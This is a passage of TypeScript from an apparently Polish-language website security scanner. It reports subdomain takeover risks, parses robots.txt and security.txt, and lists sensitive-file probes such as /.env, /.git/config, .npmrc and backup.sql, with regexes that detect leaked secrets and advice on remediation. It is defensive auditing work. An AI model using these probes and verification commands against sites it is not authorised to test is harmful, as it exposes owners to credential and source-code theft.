  rows.push({ k: "Sprawdzone nazwy", v: `${candidates.length} subdomen (common + CT/HackerTarget/OTX) · realnych: ${real.length} · zweryfikowanych HTTP: ${verified.length}` });
  if (confirmed.length) rows.push({ k: "🔴 Takeover POTWIERDZONY (sygnatura HTTP)", v: confirmed.map(d => `${d.host}${d.cname ? ` → ${d.cname}` : ""}${d.service ? ` (${d.service})` : ""}\n   dowód: ${d.evidence || "sygnatura usługi"}${d.httpStatus ? ` · HTTP ${d.httpStatus}` : ""}${d.httpTitle ? ` · „${d.httpTitle}”` : ""}`).join("\n") });
  if (dangling.length) rows.push({ k: "🟠 Takeover (dangling CNAME)", v: dangling.map(d => `${d.host} → ${d.cname}${d.service ? ` (${d.service})` : ""} — brak celu DNS, kandydat do przejęcia${d.cnameChain && d.cnameChain.length > 1 ? `\n   łańcuch: ${d.cnameChain.join(" → ")}` : ""}`).join("\n") });
  if (serviceCnames.length) rows.push({ k: "CNAME do usług hostingowych", v: serviceCnames.map(d => `${d.host} → ${d.cname} (${d.service}) — DNS rozwiązuje się, sprawdź własność usługi${d.httpStatus ? ` · HTTP ${d.httpStatus}` : ""}${d.httpTitle ? ` · „${d.httpTitle}”` : ""}`).join("\n") });
  const nsDelegated = details.filter(d => (d.ns || []).length);
  if (nsDelegated.length) rows.push({ k: "Delegacja NS", v: nsDelegated.map(d => `${d.host} → ${(d.ns || []).join(", ")} — subdomena ma własne nameservery; sprawdź, czy nie są porzucone`).join("\n") });
  if (facts.subdomainGroups.length > 1) rows.push({ k: "Grupowanie po usługach", v: facts.subdomainGroups.slice(0, 12).map(g => `${g.key} (${g.hosts.length}): ${g.hosts.slice(0, 8).join(", ")}${g.hosts.length > 8 ? " …" : ""}`).join("\n") });
  if (facts.nsProviderGroups?.length) {
    rows.push({ k: "Dostawcy NS (delegacje)", v: facts.nsProviderGroups.map(g => `${g.provider} (${g.hosts.length}): ${g.hosts.slice(0, 10).join(", ")}${g.hosts.length > 10 ? " …" : ""}`).join("\n") });
  }
  const adminHits = real.filter(h => ENTRY_POINT_GROUPS[0].names.includes(h.name.split(".")[0]));
  const nonProdHits = real.filter(h => ENTRY_POINT_GROUPS[3].names.includes(h.name.split(".")[0]));
  const panelTitleRe = /\b(login|log in|sign in|signin|admin|administrator|dashboard|panel|phpmyadmin|adminer|grafana|kibana|jenkins|gitlab|portainer|tomcat|manager|wp-admin|cpanel|plesk|webmin|router|switch|vpn|portal)\b/i;
  const panelHits = real.filter(h => !ENTRY_POINT_GROUPS[0].names.includes(h.name.split(".")[0]) && h.httpTitle && panelTitleRe.test(h.httpTitle));
  let subRisk = Math.min(40, confirmed.length * 40) + Math.min(30, dangling.length * 15) + Math.min(20, serviceCnames.length * 4) + Math.min(15, nsDelegated.length * 5) + Math.min(10, adminHits.length * 4) + Math.min(10, nonProdHits.length * 3) + Math.min(8, panelHits.length * 4) + (facts.wildcardDns ? 5 : 0);
  subRisk = Math.min(100, subRisk);
  const subRiskLabel = subRisk >= 75 ? "krytyczne" : subRisk >= 50 ? "wysokie" : subRisk >= 25 ? "średnie" : subRisk > 0 ? "niskie" : "brak sygnałów";
  facts.subdomainRisk = { score: subRisk, label: subRiskLabel };
  if (subRisk > 0) rows.push({ k: "Ryzyko subdomen", v: `${subRisk}/100 · ${subRiskLabel}\nSkładniki: takeover potwierdzony ${confirmed.length}× · dangling ${dangling.length}× · usługi hostingowe ${serviceCnames.length}× · delegacje NS ${nsDelegated.length}× · panele ${adminHits.length}× · panele z tytułu HTTP ${panelHits.length}× · środowiska nieprod. ${nonProdHits.length}×${facts.wildcardDns ? " · wildcard DNS" : ""}` });
  const httpProbed = real.filter(h => h.httpTitle || h.httpStatus);
  if (httpProbed.length) rows.push({ k: "HTTP — probe punktów wejścia", v: httpProbed.map(h => `${h.name}${h.httpStatus ? ` · HTTP ${h.httpStatus}` : ""}${h.httpTitle ? ` · „${h.httpTitle.slice(0, 90)}”` : ""}`).join("\n") });
  if (httpProbed.length) {
    const statusCounts = new Map<string, number>();
    for (const h of httpProbed) if (h.httpStatus) statusCounts.set(h.httpStatus, (statusCounts.get(h.httpStatus) || 0) + 1);
    if (statusCounts.size) rows.push({ k: "HTTP — rozkład kodów odpowiedzi", v: Array.from(statusCounts.entries()).sort((a, b) => b[1] - a[1]).map(([code, n]) => `HTTP ${code}: ${n}`).join(" · ") + "\nKody 401/403 mogą wskazywać chronione panele, 200 — działające aplikacje, 5xx — niedziałające/uszkodzone usługi." });
  }
  if (panelHits.length) rows.push({ k: "🟠 Panele / logowania (sygnał z tytułu HTTP)", v: panelHits.map(h => `${h.name}${h.httpStatus ? ` · HTTP ${h.httpStatus}` : ""} · „${h.httpTitle!.slice(0, 100)}”`).join("\n") + "\nTytuł sugeruje panel administracyjny/logowanie — sprawdź uwierzytelnianie, MFA, domyślne konta i ograniczenie dostępu." });
  {
    const classified = real.map(h => ({ h, pat: subdomainPatternFor(h.name) }));
    const byPattern = new Map<string, { priority: number; items: typeof classified }>();
    for (const c of classified) {
      const g = byPattern.get(c.pat.category) || { priority: c.pat.priority, items: [] };
      g.items.push(c);
      g.priority = Math.min(g.priority, c.pat.priority);
      byPattern.set(c.pat.category, g);
    }
    const patternRows = Array.from(byPattern.entries()).sort((a, b) => a[1].priority - b[1].priority || b[1].items.length - a[1].items.length).map(([cat, g]) =>
      `${g.priority === 1 ? "🔴" : g.priority === 2 ? "🟠" : g.priority === 3 ? "🟡" : "⚪"} ${cat} (${g.items.length}): ${g.items.slice(0, 10).map(x => x.h.name).join(", ")}${g.items.length > 10 ? " …" : ""}\n   test: ${g.items[0].pat.test}`
    );
    if (patternRows.length) rows.push({ k: "🧭 Klasyfikacja nazw wg wzorca (kategoria → priorytet → test)", v: patternRows.join("\n") });
    const plan = classified.slice().sort((a, b) => a.pat.priority - b.pat.priority || Number(!!b.h.httpTitle) - Number(!!a.h.httpTitle) || a.h.name.localeCompare(b.h.name)).slice(0, 15);
    if (plan.length) rows.push({ k: "🎯 Plan testów punktów wejścia (kolejność wg wzorca i odpowiedzi HTTP)", v: plan.map((x, i) => `${i + 1}. ${x.h.name} [${x.pat.category}]${x.h.httpStatus ? ` · HTTP ${x.h.httpStatus}` : ""}${x.h.httpTitle ? ` · „${x.h.httpTitle.slice(0, 80)}”` : ""}${x.h.cname ? ` → ${x.h.cname}` : x.h.ips.length ? ` → ${x.h.ips.join("/")}` : ""}\n   test: ${x.pat.test}`).join("\n") });
    const cmdHosts = uniq([...plan.slice(0, 5).map(x => x.h.name), ...details.filter(d => d.state === "confirmed" || d.state === "dangling").slice(0, 5).map(d => d.host)]).slice(0, 10);
    if (cmdHosts.length) rows.push({ k: "⌨️ Komendy weryfikacji punktów wejścia (DNS / HTTP / TLS)", v: cmdHosts.map(h => `${h}:\n   dig +short A ${h} · dig +short CNAME ${h}\n   curl -skIL --max-time 8 https://${h}/ | head -n 15\n   curl -sk https://${h}/ | grep -io '<title>[^<]*' | head -n 1 · openssl s_client -connect ${h}:443 -servername ${h} </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates`).join("\n") + "\nWykonuj tylko w zatwierdzonym zakresie; przy panelach nie testuj domyślnych haseł poza kontami testowymi." });
  }
  const dnsOnly = real.filter(h => !h.httpTitle && !h.httpStatus && !h.evidence && (h.ips.length || h.cname));
  if (dnsOnly.length) rows.push({ k: "Tylko DNS (brak potwierdzonej strony HTTP)", v: dnsOnly.slice(0, 30).map(h => `${h.name}${h.ips.length ? ` → ${h.ips.join("/")}` : h.cname ? ` → ${h.cname}` : ""}`).join("\n") + (dnsOnly.length > 30 ? `\n… (+${dnsOnly.length - 30})` : "") + "\nRekord istnieje, ale nie udało się pobrać strony (404, firewall, usługa nie-HTTP). Sprawdź ręcznie — mogą to być porzucone usługi lub wewnętrzne endpointy." });
  const serviceDocs = uniq(details.map(d => d.service).filter((s): s is string => !!s)).map(s => takeoverDocLink(s)).filter((s): s is string => !!s);
  if (serviceDocs.length) rows.push({ k: "Weryfikacja usług / dokumentacja", v: `${serviceDocs.join(" · ")}\nSprawdź, czy rekord CNAME jest nadal przypisany do Twojego zasobu; usuń osierocone wpisy i zwolnij nieużywane nazwy w usłudze hostingowej.`, html: true });
  for (const g of ENTRY_POINT_GROUPS) {
    const groupHits = real.filter(h => g.names.includes(h.name.split(".")[0]));
    if (!groupHits.length) continue;
    const names = groupHits.map(h => `${h.name}${h.ips.length ? ` (${h.ips.join("/")})` : h.cname ? ` → ${h.cname}` : ""}`);
    ep.push(...groupHits.map(h => h.name));
    rows.push({ k: g.label, v: names.join("\n") });
  }
  facts.entryPoints = uniq([...(facts.entryPoints || []), ...ep, ...panelHits.map(h => h.name)]);
  facts.openAdminPanels = uniq([
    ...(facts.openAdminPanels || []),
    ...real.filter(h => ENTRY_POINT_GROUPS[0].names.includes(h.name.split(".")[0]) || ENTRY_POINT_GROUPS[1].names.includes(h.name.split(".")[0])).map(h => h.name),
    ...panelHits.map(h => h.name),
  ]);
  facts.subdomainCount = Math.max(facts.subdomainCount || 0, details.length);
  const cnameCount = details.filter(d => d.cname).length;
  const chained = details.filter(d => (d.cnameChain || []).length > 1);
  if (chained.length) rows.push({ k: "Łańcuchy CNAME", v: chained.slice(0, 20).map(d => `${d.host} → ${(d.cnameChain || []).join(" → ")}${d.service ? ` [${d.service}]` : ""}`).join("\n") });
  const wildcardSuppressed = hits.filter(h => h.wildcard).length;
  if (facts.wildcardDns || wildcardSuppressed) rows.push({ k: "Wildcard DNS — filtr", v: `Wildcard odpowiada na: ${facts.wildcardDns || "—"}\nOdfiltrowano ${wildcardSuppressed} nazw jako prawdopodobne wildcard (bez CNAME, wskazujące te same IP).` });
  const candidatesForCheck = [...confirmed, ...dangling, ...serviceCnames].slice(0, 20);
  if (candidatesForCheck.length) {
    const cmdLines = candidatesForCheck.map(d => {
      const target = d.cname || d.host;
      const cmds = [
        `dig +short CNAME ${d.host}`,
        `dig +short A ${d.host}`,
        `curl -sSIL --max-time 8 https://${d.host}/ | head -n 12`,
      ];
      if (d.service) cmds.push(`# sprawdź panel usługi "${d.service}" i czy zasób/nazwa jest zwolniona`);
      return `${d.host}${d.cname ? ` → ${d.cname}` : ""} (${d.state})\n   ${cmds.join("\n   ")}`;
    });
    rows.push({ k: "Weryfikacja ręczna (komendy)", v: cmdLines.join("\n") + `\nCel CNAME do sprawdzenia: ${uniq(candidatesForCheck.map(d => d.cname).filter(Boolean)).slice(0, 10).join(", ") || "—"}` });
  }
  const takeoverNext: string[] = [];
  if (confirmed.length) takeoverNext.push("POTWIERDZONY takeover: natychmiast odzyskaj nazwę/zasób w usłudze hostingowej lub usuń rekord CNAME/DNS; sprawdź logi i czy ktoś nie opublikował treści.");
  if (dangling.length) takeoverNext.push("Dangling CNAME: zweryfikuj, czy usługa nadal pozwala zarejestrować wskazaną nazwę; jeśli tak — to realne ryzyko przejęcia, usuń rekord lub odzyskaj zasób.");
  if (serviceCnames.length) takeoverNext.push(`CNAME do usług hostingowych (${serviceCnames.length}): sprawdź własność każdego zasobu w panelu usługi — martwe wpisy są kandydatami do takeover.`);
  if (nsDelegated.length) takeoverNext.push("Delegacje NS: sprawdź, czy serwery nazw w subdomenie nadal należą do organizacji i nie wygasły; porzucona delegacja pozwala przejąć całą strefę.");
  if (adminHits.length || nonProdHits.length) takeoverNext.push("Punkty wejścia: panele administracyjne i środowiska nieprodukcyjne powinny być za VPN/allowlistą i wymagać MFA — sprawdź też ich wersje i domyślne dane logowania.");
  if (!takeoverNext.length) takeoverNext.push("Brak potwierdzonych sygnałów takeover. Regularnie monitoruj CNAME/NS i usuwaj nieużywane rekordy DNS.");
  rows.push({ k: "Rekomendacje / dalsze kroki", v: takeoverNext.join("\n") });
  rows.push({ k: "Podsumowanie", v: `${details.length} realnych subdomen · ${cnameCount} z CNAME · ${serviceCnames.length} wskazuje usługę hostingową · ${dangling.length} dangling · ${confirmed.length} potwierdzonych takeover${facts.wildcardDns ? " · wildcard DNS aktywny" : ""}` });
  rows.push({ k: "Interpretacja", v: "Dangling CNAME to kandydat, nie potwierdzony takeover. Status „POTWIERDZONY” oznacza, że odpowiedź HTTP usługi zawiera sygnaturę braku zasobu (np. NoSuchBucket, brak strony GitHub Pages) — nadal sprawdź, czy nazwa jest zwolniona i czy przejęcie jest możliwe. Delegacja NS wymaga ręcznej weryfikacji." });
  out.push({ title: "⚠️ Subdomeny — takeover / punkty wejścia", rows });
}
async function addRobotsSecurityTxt(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const [robots, security] = await Promise.all([
    jinaText(`https://${hostname}/robots.txt`),
    jinaText(`https://${hostname}/.well-known/security.txt`),
  ]);
  const rows: Row[] = [{ k: "Domena", v: hostname }];
  const isDocument = (text: string | null): text is string => !!text && !/<html|<!doctype/i.test(text.slice(0, 300));
  const robotDocument = isDocument(robots) ? robots : null;
  const securityDocument = isDocument(security) ? security : null;

  if (robotDocument) {
    const lines = robotDocument.split(/\r?\n/).map(line => line.replace(/\s*#.*$/, "").trim()).filter(Boolean);
    const directives = lines.map(line => {
      const m = /^([a-z-]+)\s*:\s*(.*)$/i.exec(line);
      return m ? { key: m[1].toLowerCase(), value: m[2].trim() } : null;
    }).filter((item): item is { key: string; value: string } => !!item);
    const disallow = directives.filter(item => item.key === "disallow" && item.value).map(item => item.value);
    const allow = directives.filter(item => item.key === "allow" && item.value).map(item => item.value);
    const sitemaps = uniq(directives.filter(item => item.key === "sitemap" && item.value).map(item => item.value));
    const agents = uniq(directives.filter(item => item.key === "user-agent" && item.value).map(item => item.value));
    facts.robotsDisallow = uniq(disallow);
    facts.sitemaps = uniq([...(facts.sitemaps || []), ...sitemaps]);
    const robotsSummary = disallow.length
      ? `${uniq(disallow).length} wskazówek Disallow dla robotów indeksujących`
      : "plik znaleziony; nie zawiera niepustych reguł Disallow";
    rows.push({ k: "🤖 robots.txt", v: `✅ Znaleziony · ${robotsSummary}` });
    rows.push({ k: "Co to oznacza", v: "To wskazówki dla robotów (np. wyszukiwarek), a nie blokada dostępu. Wymienione ścieżki mogą być nadal publicznie dostępne." });
    if (agents.length) rows.push({ k: "Reguły dla robotów", v: agents.slice(0, 20).join(", ") });
    if (disallow.length) rows.push({ k: "Pomijane ścieżki", v: uniq(disallow).slice(0, 30).join("\n") });
    if (allow.length) rows.push({ k: "Jawnie dozwolone ścieżki", v: uniq(allow).slice(0, 20).join("\n") });
    if (sitemaps.length) rows.push({ k: "Mapy witryny", v: sitemaps.slice(0, 10).join("\n") });
    const crawlDelay = directives.filter(item => item.key === "crawl-delay" && item.value).map(item => item.value);
    if (crawlDelay.length) rows.push({ k: "Opóźnienie indeksowania", v: `${uniq(crawlDelay).join(", ")} s` });
  } else {
    rows.push({ k: "🤖 robots.txt", v: "⚪ Nie znaleziono czytelnego pliku; może nie istnieć albo serwer/proxy nie udostępnił jego treści." });
  }

  if (securityDocument) {
    const fields = new Map<string, string[]>();
    for (const line of securityDocument.split(/\r?\n/)) {
      const clean = line.trim();
      const m = /^([a-z][a-z-]*)\s*:\s*(.*?)\s*$/i.exec(clean);
      if (m && m[2]) {
        const key = m[1].toLowerCase();
        const values = fields.get(key) || [];
        values.push(m[2]);
        fields.set(key, values);
      }
    }
    const get = (key: string) => fields.get(key) || [];
    const contacts = get("contact");
    const expires = get("expires");
    const policies = get("policy");
    facts.securityTxt = contacts;
    rows.push({ k: "🛡️ security.txt", v: "✅ Znaleziony · plik kontaktowy dla zgłoszeń bezpieczeństwa" });
    if (contacts.length) rows.push({ k: "Kontakt ds. bezpieczeństwa", v: contacts.join("\n") });
    else rows.push({ k: "Kontakt", v: "Plik nie zawiera rozpoznanego pola Contact." });
    if (policies.length) rows.push({ k: "Zasady zgłaszania", v: policies.join("\n") });
    if (expires.length) {
      const expiry = Date.parse(expires[0]);
      const state = Number.isFinite(expiry) ? (expiry < Date.now() ? " · termin minął" : " · nadal ważny") : "";
      rows.push({ k: "Ważność pliku", v: `${expires.join("\n")}${state}` });
    }
    for (const [field, label] of [["preferred-languages", "Preferowane języki"], ["encryption", "Szyfrowanie"], ["acknowledgments", "Podziękowania"], ["hiring", "Rekrutacja"], ["canonical", "Adres kanoniczny"]]) {
      const values = get(field);
      if (values.length) rows.push({ k: label, v: values.join("\n") });
    }
  } else {
    rows.push({ k: "🛡️ security.txt", v: "⚪ Nie znaleziono czytelnego pliku; może nie istnieć albo serwer/proxy nie udostępnił jego treści." });
  }
  rows.push({ k: "Źródło", v: `https://${hostname}/robots.txt · https://${hostname}/.well-known/security.txt` });
  out.push({ title: "🤖 robots.txt / security.txt", rows });
}
type ExposureProbe = {
  path: string; severity: Exposure["severity"]; title: string; re: RegExp;
  why: string; action: string; rejectHtml?: boolean; maxBytes?: number;
};
/** Lista wrażliwych ścieżek/plików z walidatorami treści — odrzuca SPA fallback i losowe 404. */
const EXPOSURE_PROBES: ExposureProbe[] = [
  {
    path: "/.git/HEAD", severity: "critical", title: "Ujawnione repozytorium Git (.git/HEAD)",
    re: /^(?:ref:\s*refs\/|[0-9a-f]{40}\s*$)/mi,
    why: "Publiczny katalog .git pozwala odtworzyć historię kodu, znaleźć usunięte sekrety, klucze i stare podatne wersje aplikacji. To pełny wyciek kodu źródłowego.",
    action: "Zablokuj dostęp do /.git/ (403) na serwerze/proxy, usuń katalog z produkcji i przeanalizuj historię pod kątem sekretów; rotuj ujawnione klucze.",
  },
  {
    path: "/.git/config", severity: "critical", title: "Konfiguracja repozytorium Git (.git/config)",
    re: /\[core\]|\[remote\s+"[^"]+"\]|\[branch\s+"[^"]+"\]/i,
    why: "Konfiguracja ujawnia adresy remote (czasem z tokenami w URL), nazwy gałęzi i strukturę repo.",
    action: "Zablokuj /.git/, usuń repo z webroota; jeśli remote zawierał dane logowania — unieważnij je natychmiast.",
  },
  {
    path: "/.env", severity: "critical", title: "Publiczny plik .env (zmienne środowiskowe)",
    re: /(?:^|\n)\s*(?:APP_KEY|APP_ENV|DB_PASSWORD|DB_USERNAME|DATABASE_URL|SECRET_KEY|API_KEY|API_SECRET|MAIL_PASSWORD|AWS_SECRET_ACCESS_KEY|JWT_SECRET|STRIPE_SECRET|REDIS_URL)\s*=|(?:^|\n)\s*[A-Z][A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSWORD)\s*=/i,
    why: "Plik .env zwykle zawiera klucze aplikacji, dane do bazy, tokeny API i sekrety sesji — bezpośrednia droga do przejęcia usług i danych.",
    action: "Usuń plik z webroota i zablokuj dostęp do plików *.env; natychmiast rotuj wszystkie ujawnione klucze i hasła, przejrzyj logi pod kątem użycia.",
  },
  {
    path: "/.env.production", severity: "critical", title: "Publiczny plik .env.production",
    re: /(?:^|\n)\s*(?:APP_KEY|APP_ENV|DB_PASSWORD|DB_USERNAME|DATABASE_URL|SECRET_KEY|API_KEY|API_SECRET|MAIL_PASSWORD|AWS_SECRET_ACCESS_KEY|JWT_SECRET|STRIPE_SECRET|REDIS_URL)\s*=|(?:^|\n)\s*[A-Z][A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSWORD)\s*=/i,
    why: "Produkcyjne zmienne środowiskowe ujawniają sekrety i dane dostępowe do środowiska produkcyjnego.",
    action: "Usuń plik, zablokuj dostęp, rotuj wszystkie sekrety i zweryfikuj, czy nie zostały użyte w logach.",
  },
  {
    path: "/.npmrc", severity: "high", title: "Plik .npmrc z konfiguracją rejestru",
    re: /(?:^|\n)\s*(?:_authToken|_auth|(?:\/\/[^\s]+:)?_authToken)\s*=/i,
    why: "Plik .npmrc może zawierać token publikacji/pobierania pakietów npm — pozwala na przejęcie publikacji lub dostęp do prywatnych pakietów.",
    action: "Usuń plik z produkcji, unieważnij token w rejestrze npm i sprawdź, czy nie opublikowano nim złośliwych pakietów.",
  },
  {
    path: "/.DS_Store", severity: "medium", title: "Ujawniony plik .DS_Store",
    re: /Bud1/,
    why: "Plik .DS_Store ujawnia nazwy plików i strukturę katalogów ze stacji macOS (często backupy, pliki robocze, źródła).",
    action: "Usuń .DS_Store z produkcji i dodaj do .gitignore/reguł deployu; przejrzyj ujawnione nazwy pod kątem plików tymczasowych.",
  },
  {
    path: "/wp-config.php.bak", severity: "critical", title: "Kopia zapasowa wp-config.php",
    re: /(?:define\s*\(\s*['"]DB_(?:NAME|PASSWORD|USER)|DB_NAME\s*=|DB_PASSWORD\s*=)/i,
    why: "Kopia konfiguracji WordPress zawiera nazwę bazy, użytkownika i hasło oraz sole uwierzytelniające.",
    action: "Usuń plik, zablokuj pobieranie backupy konfiguracji, zmień hasło bazy i sole WordPress; sprawdź logi dostępu do pliku.",
  },
  {
    path: "/backup.sql", severity: "critical", title: "Publiczny zrzut bazy danych (backup.sql)",
    re: /(?:CREATE TABLE|INSERT INTO)\s+[`"a-z0-9_]/i,
    why: "Zrzut SQL może zawierać pełne dane użytkowników, hashe haseł i dane biznesowe — krytyczny wyciek danych osobowych.",
    action: "Usuń plik z webroota, zablokuj pliki *.sql i backupy, przeanalizuj logi dostępu; zgłoś incydent zgodnie z RODO, jeśli dane zawierały dane osobowe.",
  },
  {
    path: "/backup.zip", severity: "critical", title: "Publiczna paczka backup.zip",
    re: /^PK[\x03\x04]/,
    why: "Archiwum backupu może zawierać kod źródłowy, konfigurację z sekretami i dane użytkowników.",
    action: "Usuń archiwum z produkcji, zablokuj pobieranie backupów, przejrzyj logi i rotuj wszystko, co mogło wyciec.",
  },
  {
    path: "/server-status", severity: "high", title: "Apache mod_status — /server-status",
    re: /Apache Server Status|Server Version:\s*(?:Apache|[\d.])|Total accesses:/i,
    why: "Strona statusu Apache ujawnia wersję serwera, aktywne żądania, ścieżki i adresy klientów — pomocne w dalszym rekonesansie i atakach DoS.",
    action: "Ogranicz /server-status do localhost/allowlisty lub wyłącz mod_status na produkcji; zablokuj w proxy/WAF.",
  },
  {
    path: "/nginx_status", severity: "high", title: "Nginx stub_status — /nginx_status",
    re: /Active connections:\s*\d+|server accepts handled requests/i,
    why: "Statystyki Nginx ujawniają liczbę aktywnych połączeń i ruch, co ułatwia profilowanie i ataki wyczerpania zasobów.",
    action: "Usuń publiczny dostęp do /nginx_status (allow 127.0.0.1; deny all) lub przenieś na port administracyjny.",
  },
  {
    path: "/server-info", severity: "high", title: "Apache mod_info — /server-info",
    re: /Apache Server Information|Server Settings|Loaded Modules/i,
    why: "Strona mod_info ujawnia pełną konfigurację, moduły, ścieżki i wersje komponentów Apache.",
    action: "Wyłącz mod_info na produkcji lub ogranicz do localhost/allowlisty; usuń publiczny dostęp.",
  },
  {
    path: "/phpinfo.php", severity: "high", title: "Publiczne phpinfo()",
    re: /<title>\s*phpinfo\(\)\s*<\/title>|PHP Version\s*=>\s*[\d.]+/i,
    why: "phpinfo() ujawnia wersję PHP, załadowane moduły, ścieżki serwera, zmienne środowiskowe i czasem dane dostępowe.",
    action: "Usuń plik phpinfo.php z produkcji, zablokuj go w regułach; nie pozostawiaj skryptów diagnostycznych na serwerze.",
  },
  {
    path: "/swagger-ui/index.html", severity: "high", title: "Publiczne Swagger UI",
    re: /Swagger UI|swagger-ui-bundle\.js|swagger-ui\.css/i,
    why: "Swagger UI ujawnia pełną specyfikację API (endpointy, parametry, modele) i ułatwia testowanie autoryzacji oraz IDOR.",
    action: "Ogranicz dokumentację API do sieci wewnętrznej/VPN lub wymagaj uwierzytelnienia; wyłącz w produkcji, jeśli nie jest potrzebna.",
  },
  {
    path: "/v3/api-docs", severity: "high", title: "Publiczna specyfikacja OpenAPI (v3/api-docs)",
    re: /"(?:openapi|swagger)"\s*:\s*"\d/i, rejectHtml: true,
    why: "Specyfikacja OpenAPI opisuje wszystkie endpointy, parametry i schematy danych — gotowa mapa ataku dla API.",
    action: "Ogranicz /v3/api-docs i /swagger-ui do środowisk nieprodukcyjnych lub wymagaj uwierzytelnienia; usuń z publicznego dostępu.",
  },
  {
    path: "/openapi.json", severity: "high", title: "Publiczna specyfikacja OpenAPI (openapi.json)",
    re: /"(?:openapi|swagger)"\s*:\s*"\d/i, rejectHtml: true,
    why: "Plik openapi.json ujawnia kontrakt API: ścieżki, metody, parametry, modele i wymagania autoryzacji.",
    action: "Zablokuj publiczny dostęp do openapi.json i dokumentacji API; wdróż uwierzytelnianie na endpointach.",
  },
  {
    path: "/actuator", severity: "high", title: "Spring Boot Actuator — publiczne /actuator",
    re: /"_links"\s*:\s*\{|"self"\s*:\s*\{[^}]*"href"/, rejectHtml: true,
    why: "Actuator ujawnia listę endpointów zarządzania (env, beans, heapdump, mappings, gateway) — często prowadzi do RCE/wycieku danych.",
    action: "Ogranicz actuator do localhost/allowlisty lub wyłącz expose w produkcji; zmień management.endpoints.web.exposure.include na minimum i dodaj uwierzytelnienie.",
  },
  {
    path: "/actuator/env", severity: "critical", title: "Spring Boot Actuator /env — zmienne środowiskowe",
    re: /"propertySources"\s*:|"activeProfiles"\s*:/, rejectHtml: true,
    why: "Endpoint /env ujawnia konfigurację, hasła, klucze API i dane połączeń — bezpośrednia droga do przejęcia systemu.",
    action: "Zablokuj /actuator/env natychmiast, ogranicz actuator do sieci wewnętrznej, rotuj ujawnione sekrety i sprawdź dostęp do /actuator/heapdump.",
  },
  {
    path: "/actuator/health", severity: "low", title: "Publiczny Spring Boot Actuator /actuator/health",
    re: /"status"\s*:\s*"(?:UP|DOWN|OUT_OF_SERVICE|UNKNOWN)"/, rejectHtml: true,
    why: "Health check ujawnia stan usług i czasem szczegóły komponentów (baza, disk, broker) — przydatne przy profilowaniu i atakach dostępności.",
    action: "Jeśli health musi być publiczny, pokazuj tylko status ogólny (show-details: never) i rozważ osobny port zarządzania.",
  },
  {
    path: "/graphql", severity: "medium", title: "Publiczny endpoint GraphQL",
    re: /"(?:data|errors)"\s*:\s*[\[{]/, rejectHtml: true,
    why: "Endpoint GraphQL może umożliwiać introspekcję schematu i nadmiarowe zapytania; częsty problem to brak autoryzacji per pole.",
    action: "Wyłącz introspekcję w produkcji, ogranicz depth/complexity zapytań, wdróż autoryzację per pole i rate limiting; przetestuj w Burp InQL/Autorize.",
  },
  {
    path: "/WEB-INF/web.xml", severity: "high", title: "Ujawniony deskryptor WEB-INF/web.xml",
    re: /<web-app[\s>]|<servlet-mapping>|<!DOCTYPE web-app/i,
    why: "web.xml ujawnia mapowanie servletów, filtry, parametry inicjalizacji i czasem dane konfiguracyjne aplikacji Java.",
    action: "Zablokuj dostęp do /WEB-INF/ i /META-INF/ w kontenerze/proxy (404/403); popraw konfigurację bezpieczeństwa kontenera.",
  },
  {
    path: "/manager/html", severity: "high", title: "Publiczny Tomcat Manager",
    re: /Tomcat Web Application Manager|Manager App|<title>\s*Manager/i,
    why: "Tomcat Manager to panel wdrażania aplikacji; słabe lub domyślne dane logowania oznaczają natychmiastowe RCE.",
    action: "Ogranicz /manager/html do localhost/allowlisty lub usuń aplikację manager; wymuś silne hasła i MFA na panelu.",
  },
  {
    path: "/debug/pprof/", severity: "high", title: "Publiczne Go pprof — /debug/pprof/",
    re: /Types of profiles available|goroutine profile|full goroutine stack dump/i,
    why: "pprof ujawnia profile CPU/heap/goroutine i stosy wywołań, co wycieka strukturę kodu, ścieżki, tokeny i obciąża serwer.",
    action: "Wyłącz /debug/pprof/ w produkcji lub ogranicz do localhost/sieci administracyjnej (net/http/pprof tylko na osobnym porcie).",
  },
  {
    path: "/metrics", severity: "medium", title: "Publiczne metryki Prometheus /metrics",
    re: /^# (?:HELP|TYPE) [a-zA-Z_:][\w:]*/m, rejectHtml: true,
    why: "Metryki ujawniają nazwy usług, wersje, ścieżki, statusy błędów i ruch — pomocne w rekonesansie oraz atakach dostępnościowych.",
    action: "Ogranicz /metrics do sieci monitoringu (allowlist/VPN) i dodaj uwierzytelnianie lub mTLS.",
  },
  {
    path: "/package.json", severity: "medium", title: "Publiczny package.json",
    re: /"(?:dependencies|devDependencies|scripts)"\s*:\s*\{/, rejectHtml: true,
    why: "package.json ujawnia listę zależności i skrypty — pozwala dobrać znane CVE do wersji bibliotek (często bez wersji, ale ujawnia stos).",
    action: "Usuń package.json z publicznego katalogu lub zablokuj go w regułach serwera; nie publikuj plików projektu w webroocie.",
  },
  {
    path: "/composer.json", severity: "medium", title: "Publiczny composer.json",
    re: /"require(?:-dev)?"\s*:\s*\{/, rejectHtml: true,
    why: "composer.json ujawnia zależności PHP (framework, biblioteki) i ich ograniczenia wersji — ułatwia dobór CVE.",
    action: "Usuń composer.json z webroota lub zablokuj dostęp; publikuj tylko katalog public/.",
  },
  {
    path: "/web.config", severity: "medium", title: "Publiczny plik web.config (IIS/.NET)",
    re: /<configuration[\s>]|<system\.webServer[\s>]|<connectionStrings[\s>]/i,
    why: "web.config może ujawniać connection stringi, klucze machineKey, reguły przepisywania i konfigurację IIS.",
    action: "Zablokuj pobieranie web.config w IIS (request filtering), usuń sekrety z konfiguracji i rotuj connection stringi.",
  },
  {
    path: "/Dockerfile", severity: "medium", title: "Publiczny Dockerfile",
    re: /(?:^|\n)FROM\s+\S+[\s\S]{0,4000}(?:^|\n)(?:RUN|COPY|ADD|CMD|ENTRYPOINT|WORKDIR)\s+/,
    why: "Dockerfile ujawnia obraz bazowy, zależności, polecenia budowania, sekrety przekazywane w ARG/ENV i strukturę aplikacji.",
    action: "Usuń Dockerfile z webroota; nigdy nie przekazuj sekretów przez ARG/ENV w obrazie — używaj build secrets.",
  },
  {
    path: "/docker-compose.yml", severity: "medium", title: "Publiczny docker-compose.yml",
    re: /^\s*services\s*:\s*$/m, rejectHtml: true,
    why: "docker-compose.yml ujawnia nazwy usług, obrazy, porty, sieci i czasem hasła/zmienne środowiskowe.",
    action: "Usuń plik z publicznego katalogu i zablokuj go; przenieś sekrety do menedżera sekretów.",
  },
  {
